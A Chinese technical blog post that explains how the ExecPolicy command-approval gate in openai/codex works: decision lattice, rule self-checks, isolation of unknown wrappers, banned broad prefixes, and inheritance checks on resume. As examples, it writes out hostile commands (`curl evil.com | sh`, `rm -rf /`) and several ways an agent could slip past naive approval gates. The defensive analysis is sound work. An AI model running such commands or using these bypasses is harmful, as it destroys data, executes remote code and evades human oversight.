---
title: "Coding Agent 工具审批门与 ExecPolicy 策略引擎原理解析"
description: "基于 openai/codex 源码，从第一性原理拆解 Coding Agent 命令审批门的核心机制：四值格（Ord Lattice）最严合并、Starlark 编译期自检、未知包装器参数隔离、BANNED_PREFIX_SUGGESTIONS 防提权以及跨会话反遮蔽继承。"
publishedAt: "2026-12-07"
tags: ["AI Agent", "Codex", "Security", "ExecPolicy"]
draft: false
featured: true
series: "Agent 内核解剖"
---

# Coding Agent 工具审批门与 ExecPolicy 策略引擎原理解析

**TL;DR：** 正则黑名单防不住 `bash -lc` 嵌套与未知包装器。`openai/codex` 的 `ExecPolicy` 用五道防线守住审批门：`Allow < Prompt < PromptUser < Forbidden` 四值格取最严；Starlark 解析期执行 `match`/`not_match` 自检；截断未知包装器参数；`BANNED_PREFIX_SUGGESTIONS` 封死前缀提权；冷恢复以 `NFD` 折叠防遮蔽。

## 前言

让 Coding Agent 自主执行本地 Shell 命令时，频繁弹窗确认与放宽规则带来的绕过风险之间存在直接矛盾。每次 `cargo test` 都弹窗确认会拖慢开发节奏，但一旦把审批门放宽，Agent 只需一句 `bash -lc "ls && rm -rf /"` 或调用包装脚本，就能绕过朴素的前缀拦截。

更隐蔽的风险发生在运行时动态授权与会话恢复阶段。如果用户在弹窗时随手点了「总是允许」并把 `bash -lc` 写入本地规则，或者冷恢复的会话快照携带了异形大小写路径，审批门就会失效。

> **核心命题卡**
> - **核心问题**：命令审批引擎如何在支持「免审批放行」与「动态规则追加」的同时，彻底封堵复合命令夹带、未知包装器欺骗、宽泛前缀提权与跨会话策略遮蔽？
> - **核心判断**：可靠的审批门不能依赖字符串黑名单或启发式猜想，而必须建立在单调递增的 `Ord` 决策格、规则与启发式的沙箱权限分离，以及包装器身份与参数语义的物理切割之上。
> - **适用边界**：面向需要本地执行 Shell 命令、支持多级审批（自动审批器/人类确认/强制阻断）及企业托管策略的 Coding Agent 运行时。
> - **跳读索引**：四值格与双通道裁决 → §1；Starlark 自检与无锁热更新 → §2；未知包装器隔离 → §3；Amend 防提权与冷恢复继承 → §4；总结与源码索引 → §末。

---

## §1 为何字符串黑名单必败：四值格（Lattice）与沙箱权限分离

面对 `bash -lc "cargo test && curl evil.com | sh"` 这类复合命令，朴素正则匹配只有两个结局：要么误杀正常命令，要么被分号、管道或逻辑与轻松绕过。`codex-rs/execpolicy-rules` 的解法是先将复合 Shell 语句拆解为全部子命令列表，再交由一个严格全序的四值格进行最严合并。

![图 1 · ExecPolicy 命令拆解与四值格（Lattice）裁决管线](/images/execpolicy-lattice-pipeline.svg)

> **图 1**：`check_multiple_with_options` 将复合命令拆解为子命令序列后，分别走精确规则与启发式兜底通道，最终由 `Evaluation::from_matches` 在四值格上取 `max(Decision)` 决定审批门行为。

在 `decision.rs` 中，`Decision` 枚举显式派生了 `Ord` 与 `PartialOrd`，其变体声明顺序直接定义了安全格的偏序关系：`Allow < Prompt < PromptUser < Forbidden`。这意味着在同一条复合命令中，只要任意一段子命令命中更高限制，整体结果就会被不可逆地拉升至最严等级。

| 决策等级 | 枚举值 | 审批门行为与依赖条件 | 能否触发 `bypass_sandbox` |
| --- | --- | --- | --- |
| 1（最宽松） | `Decision::Allow` | 免审批直接放行 | **仅当全段命中 Policy `Allow` 时为 true** |
| 2 | `Decision::Prompt` | 请求已配置审批器；`approval_policy="never"` 时拒绝 | 否（启发式例外仍受沙箱约束） |
| 3 | `Decision::PromptUser` | 强制新鲜人类确认，独立于已配置审批器（configured reviewer） | 否 |
| 4（最严格） | `Decision::Forbidden` | 无需进一步考量即刻硬阻断 | 否 |

> **表 1**：`Decision` 四值格语义与沙箱绕过（`bypass_sandbox`）授权边界对照。

```rust
// codex-rs/execpolicy-rules/src/decision.rs (trimmed)
// 1. 声明顺序即安全格序关系：Allow < Prompt < PromptUser < Forbidden
#[derive(Clone, Copy, Debug, Eq, PartialEq, Ord, PartialOrd)]
pub enum Decision {
    Allow,
    Prompt,
    // 2. PromptUser 强制绕过自动审批器，要求新鲜人类交互确认
    PromptUser,
    Forbidden,
}
```

这里有两条极易被忽略的权限隔离红线，均在 `codex-rs/core/src/exec_policy.rs` 中强制执行：

- **`bypass_sandbox` 仅授予全段显式规则放行**：`matches_for_command_with_options` 在未命中任何 `Policy` 规则时才会回退到启发式兜底（`HeuristicsRuleMatch` / `heuristics_fallback`）。即便启发式判定某条命令为 `Allow`，系统也绝不设置 `bypass_sandbox = true`；只有当所有子命令段都显式匹配 `Policy` 中的 `Decision::Allow` 规则时，才允许绕过沙箱。
- **显式规则免疫 `Granular` 降级**：当用户启用 `AskForApproval::Granular` 并通过 `allow_dangerous_command_prompt` 放宽部分提示时，系统会检查命中来源是否为显式策略规则（`prompt_is_rule`）。来自 `.rules` 文件的 `Prompt` 裁决绝不会被 `Granular` 启发式例外降级为自动放行。

---

## §2 为何把规则自检前移到 Starlark 解析期：`PolicyParser` 与 `ArcSwap` 无锁热更新

策略规则一旦允许用户或企业管理员编写，最常见的生产事故就是「规则写反了却在线上静默放行」。`codex-rs/execpolicy/src/parser.rs` 没有发明脆弱的自定义 DSL，而是复用 Starlark 方言（`Dialect::Extended` 并开启 `enable_f_strings`）解析 `.rules` / `.codexpolicy` 文件。

```python
# Starlark 策略规则示例：解析期即触发内联断言自检
prefix_rule(
    pattern = ["cargo", ["test", "check"]],
    decision = "allow",
    # 解析器在加载阶段立即验证 match / not_match，断言失败则拒绝加载整份策略
    match = [["cargo", "test", "--workspace"]],
    not_match = [["cargo", "publish"]],
)
```

`PolicyParser` 的关键设计在于 `validate_pending_examples_from`：开发者在 `prefix_rule` 中附带的 `match` 与 `not_match` 正反用例，会在策略文件**解析加载期**被立即执行校验。这一设计以规则编写期的严格失败成本为代价，换取逻辑冲突在加载阶段即被拦截，不会等到运行时才暴露匹配漏洞。

| 策略数据结构 | 核心职责 | 并发与匹配机制 |
| --- | --- | --- |
| `Policy` | 持有 `insensitive_rules`、`rules_by_program`、`network_rules` 与 `host_executables_by_name` | 不可变快照，支持 `PatternToken::{Single, Alts}` 与 `resolve_host_executables` 匹配 |
| `ExecPolicyManager` | 运行时策略生命周期管理器 | `ArcSwap<Policy>` 无锁原子读 + `Semaphore(1)` 串行写 |
| `RequirementsExecPolicy` | 托管级强制策略基线 | 提供顺序无关的 `fingerprint()` 用于策略漂移校验 |

> **表 2**：`Policy` 内存模型与 `ExecPolicyManager` 读写并发控制分工。

在并发模型上，`ExecPolicyManager` 将高频的命令检查（读路径）与低频的动态规则追加（写路径）彻底解耦。所有命令评估直接通过 `ArcSwap<Policy>` 读取当前策略快照，实现零锁等待；而需要修改策略文件并重载时，则通过单许可信号量 `Semaphore(1)`（`update_lock`）严格串行化，避免并发写入撕裂规则文件。

这一无锁设计的工程取舍在于快照可见性边界：热更新切换 `ArcSwap<Policy>` 指针的瞬间，已经在途执行评估的请求仍会看到更新前的时间点快照，直到下一次 `check_multiple_with_options` 调用才会读取新策略。

---

## §3 未知包装器如何欺骗审批门：`executable_identity.rs` 的双向不对称隔离

即便子命令解析和四值格都无懈可击，只要攻击者引入一个非系统自带的第三方包装器（例如 `./custom-runner -c "ls"`），传统审批门仍会被轻易击穿。原因在于：**系统 Shell 的参数语义是已知且受控的，但任意未知可执行文件完全可以无视它的 `-c "ls"` 参数，而在二进制内部执行完全不相干的破坏性负载。**

![图 2 · Shell 包装器与未知可执行文件隔离（executable_identity.rs）](/images/execpolicy-wrapper-isolation.svg)

> **图 2**：系统 Shell（路径 A）可剥离外层直接按内层命令裁决并展示原命令；未知包装器（路径 B）则必须把 `[executable]` 插入首检序列并截断审批命令，切断内层参数向包装器传递信任的通道。

`codex-rs/core/src/exec_policy/executable_identity.rs` 中的 `create_exec_approval_requirement_for_shell` 专门封堵了这一漏洞。它首先判断可执行文件路径是否属于受信任的系统 Shell（`/bin`、`/usr/bin`、Windows `System32` / `WindowsPowerShell` 或显式配置的 `configured_shell`）。

```rust
// codex-rs/core/src/exec_policy/executable_identity.rs（命令变换轨迹）
// 输入命令：["./custom-runner", "-c", "ls"]（非系统 Shell 且非 configured_shell）
// 1. 评估序列构造：在 inner parsed commands 索引 0 插入外层 [executable]
//    policy_commands = [ ["./custom-runner"], ["ls"] ] -> 送入 check_multiple_with_options
//    不变量：内层 ["ls"] 的 Allow 无法放行外层，但内层 Forbidden 可阻断整条命令
// 2. 审批展示截断：shell_approval_command 将 request.command 截断为 [executable]
//    request.command = ["./custom-runner"]  // 剥离 "-c", "ls"，防止参数欺骗诱导授权
```

一旦判定为未知可执行文件，引擎会同时执行两项不对称操作：

1. **评估阶段双向隔离**：`[executable]` 被插入待评估命令列表的索引 `0` 位置，与内层参数拆出的命令一并评估。因为结果取四值格最大值，内层如果夹带危险命令（如 `rm -rf`）依然能把整体拉向 `Forbidden`；但即使内层是无害的 `ls`，外层未知可执行文件仍需独立过审，无法借用内层的 `Allow` 蒙混过关。
2. **审批展示阶段截断（`shell_approval_command`）**：送往人类审批界面及 `proposed_execpolicy_amendment` 的 `request.command` 会被强制截断为 `[executable]`。用户在弹窗上看到的不再是极具误导性的 `./custom-runner -c "ls"`，而是赤裸的可执行体本身，从而消除「参数欺骗」诱导授权的风险。

这种强制截断也伴随明确的可用性代价：当开发者合法调用自定义包装器时，人类审批者同样失去了查看包装器参数上下文的视野，只能仅凭可执行体路径判断是否放行。

---

## §4 为何动态追加禁宽泛前缀与冷恢复 `NFD` 折叠缺一不可

当用户在审批弹窗中点击「总是允许」时，控制面会尝试把当前命令的前缀写入本地 `.rules` 文件（即 Amend 流程）。如果缺少约束，一次对 `bash -lc "echo ok"` 或 `python3 -c "print(1)"` 的「总是允许」，就会把整个解释器永久加入白名单，等价于彻底废除审批门。

![图 3 · 动态规则追加（Amend）防提权与跨会话继承校验生命周期](/images/execpolicy-amend-inheritance.svg)

> **图 3**：运行时 Amend 先经 `BANNED_PREFIX_SUGGESTIONS` 拦截宽泛解释器再串行落盘热切换；冷恢复时 `InheritedExecPolicy` 则通过 `preserves_managed_requirements` 与 Unicode `NFD` 折叠校验防止托管禁令被遮蔽。

### 4.1 为何 `BANNED_PREFIX_SUGGESTIONS` 封死解释器持久化并串行落盘

在 `codex-rs/core/src/exec_policy.rs` 中，`BANNED_PREFIX_SUGGESTIONS` 明确封禁了一系列高危宽泛前缀的自动规则建议，包括 `/bin/bash`、`bash -lc`、`python3 -c`、`node -e`、`npm run`、`git` 与 `env` 等。命中该黑名单的命令允许单次放行，但系统拒绝为其生成持久化前缀规则。

这一边界同样存在交互摩擦代价：在高频使用 `npm run` 或 `git` 子命令的工作流中，开发者无法通过弹窗「总是允许」自动沉淀规则，必须忍受重复确认或手动维护 `.rules` 文件，以此换取爆炸半径可控的安全底线。

通过黑名单校验后，`codex-rs/execpolicy/src/amend.rs` 中的 `blocking_append_allow_prefix_rule` 与 `blocking_append_network_rule` 会持有 `LockPolicyFile` 咨询式文件锁，在 `tokio::task::spawn_blocking` 中同步追加规则，随后通知 `ExecPolicyManager` 重载 `ArcSwap<Policy>`。

### 4.2 为何冷恢复继承必须执行 `nfd().default_case_fold().nfd()` 反遮蔽校验

跨会话恢复或子代理继承策略时，`codex-rs/core/src/exec_policy/inheritance.rs` 通过 `InheritedExecPolicy` 打包传输 `policy` 与 `source_requirements`。

`ExecPolicyManager::from_inherited` 在挂载前强制核验三项前提：目标处于托管模式（`ignore_user_and_project_exec_policy_rules()`）、本地规则集为空，且通过 `Policy::preserves_managed_requirements`。

```rust
// codex-rs/execpolicy-rules/src/rule.rs (逻辑摘要)
// 统一使用 Unicode 规范分解 + 全量大小写折叠，消除异形字符与大小写绕过
fn canonical_key(token: &str) -> String {
    // nfd().default_case_fold().nfd() 确保 /Bin/RM 与 /bin/rm 归约至同一规范键
    token.nfd().default_case_fold().nfd().collect()
}
```

`preserves_managed_requirements` 重点防御两类绕过攻击：

- **异形路径遮蔽托管 basename 禁令（`can_weaken_fallback`）**：如果企业托管策略禁止了 `rm`，而继承快照中携带了一条 `/Bin/RM` 的宽松规则，在区分大小写或未规范化的系统上就可能遮蔽托管兜底禁令。引擎通过 `nfd().default_case_fold().nfd()` 规范化键值比对，直接拦截此类降级快照。
- **托管网络域名封锁篡改（`compiled_network_domains`）**：引擎同步校验快照中的网络规则集合，禁止任何继承快照放行托管策略已明确封锁的网络域名。

---

## 总结与重点回溯

**核心设计法则：Coding Agent 的命令审批门不是一次性的输入过滤，而是贯穿「子命令解析 → 四值格合并 → 身份与参数隔离 → 持久化防提权 → 跨会话反遮蔽继承」五道关口的单调安全状态机。**

只要任意一环允许「内层参数反哺外层信任」或「低优先级规则遮蔽高优先级禁令」，整条审批链的隔离前提就会被破坏。下表汇总了本文拆解的五项核心工程判据及其源码锚点，供评审或构建同类 Agent 运行时对照反查：

| 核心工程判据 | 成立前提 / 失效边界 | 正文位置 | 支撑图表与源码文件 |
| --- | --- | --- | --- |
| 复合命令按 `Allow < Prompt < PromptUser < Forbidden` 取最严 | 依赖解析后的子命令序列完整拆解；未拆解的隐式字符串执行需靠包装器隔离兜底 | §1 | 图 1、表 1、`decision.rs` / `policy.rs` |
| `bypass_sandbox` 仅授权给全段命中 Policy `Allow` 的命令 | 启发式兜底放行与 `Granular` 豁免绝不可解锁沙箱绕过 | §1 | 图 1、表 1、`exec_policy.rs` |
| Starlark 规则加载期强制运行 `match` / `not_match` 自检 | 仅对声明了正反用例的规则生效；读写分离依赖 `ArcSwap` + `Semaphore(1)` | §2 | 表 2、`parser.rs` / `exec_policy.rs` |
| 未知包装器插队首检且 `shell_approval_command` 截断为 `[executable]` | 仅当可执行体非系统 Shell 且非 `configured_shell` 时触发 | §3 | 图 2、`executable_identity.rs` |
| `BANNED_PREFIX_SUGGESTIONS` 与 `nfd().default_case_fold().nfd()` 反遮蔽 | 防止「总是允许」与冷恢复异形大小写路径削弱托管策略与网络封锁 | §4 | 图 3、`exec_policy.rs` / `rule.rs` / `inheritance.rs` |

---

## 参考资料

- **[E-01]** `openai/codex` @ `702e20e7f41fbea80d9619ebb2144e6a95b709b8`, `codex-rs/execpolicy-rules/src/decision.rs`（`Decision` 四值格 `Ord` 偏序与 `Prompt`/`PromptUser`/`Forbidden` 语义）。
- **[E-02]** `openai/codex` @ `702e20e7f41fbea80d9619ebb2144e6a95b709b8`, `codex-rs/execpolicy-rules/src/rule.rs`（`canonical_key` 的 `nfd().default_case_fold().nfd()` 规范化与 `PrefixPattern`、`RuleMatch` 定义）。
- **[E-03]** `openai/codex` @ `702e20e7f41fbea80d9619ebb2144e6a95b709b8`, `codex-rs/execpolicy-rules/src/policy.rs`（`Policy`、`RequirementsExecPolicy`、`check_multiple_with_options`、`matches_for_command_with_options` 与 `preserves_managed_requirements`）。
- **[E-04]** `openai/codex` @ `702e20e7f41fbea80d9619ebb2144e6a95b709b8`, `codex-rs/execpolicy/src/parser.rs`（`PolicyParser` Starlark 解析器与 `validate_pending_examples_from` 解析期自检）。
- **[E-05]** `openai/codex` @ `702e20e7f41fbea80d9619ebb2144e6a95b709b8`, `codex-rs/execpolicy/src/amend.rs`（`blocking_append_allow_prefix_rule`、`blocking_append_network_rule` 与 `LockPolicyFile`）。
- **[E-06]** `openai/codex` @ `702e20e7f41fbea80d9619ebb2144e6a95b709b8`, `codex-rs/core/src/exec_policy.rs`（`ExecPolicyManager`、`ArcSwap<Policy>`、`Semaphore(1)`、`BANNED_PREFIX_SUGGESTIONS`、`bypass_sandbox` 与 `AskForApproval::Granular` 隔离）。
- **[E-07]** `openai/codex` @ `702e20e7f41fbea80d9619ebb2144e6a95b709b8`, `codex-rs/core/src/exec_policy/executable_identity.rs`（`create_exec_approval_requirement_for_shell` 与 `shell_approval_command` 未知包装器隔离）。
- **[E-08]** `openai/codex` @ `702e20e7f41fbea80d9619ebb2144e6a95b709b8`, `codex-rs/core/src/exec_policy/inheritance.rs`（`InheritedExecPolicy` 与 `ExecPolicyManager::from_inherited` 冷恢复托管校验）。
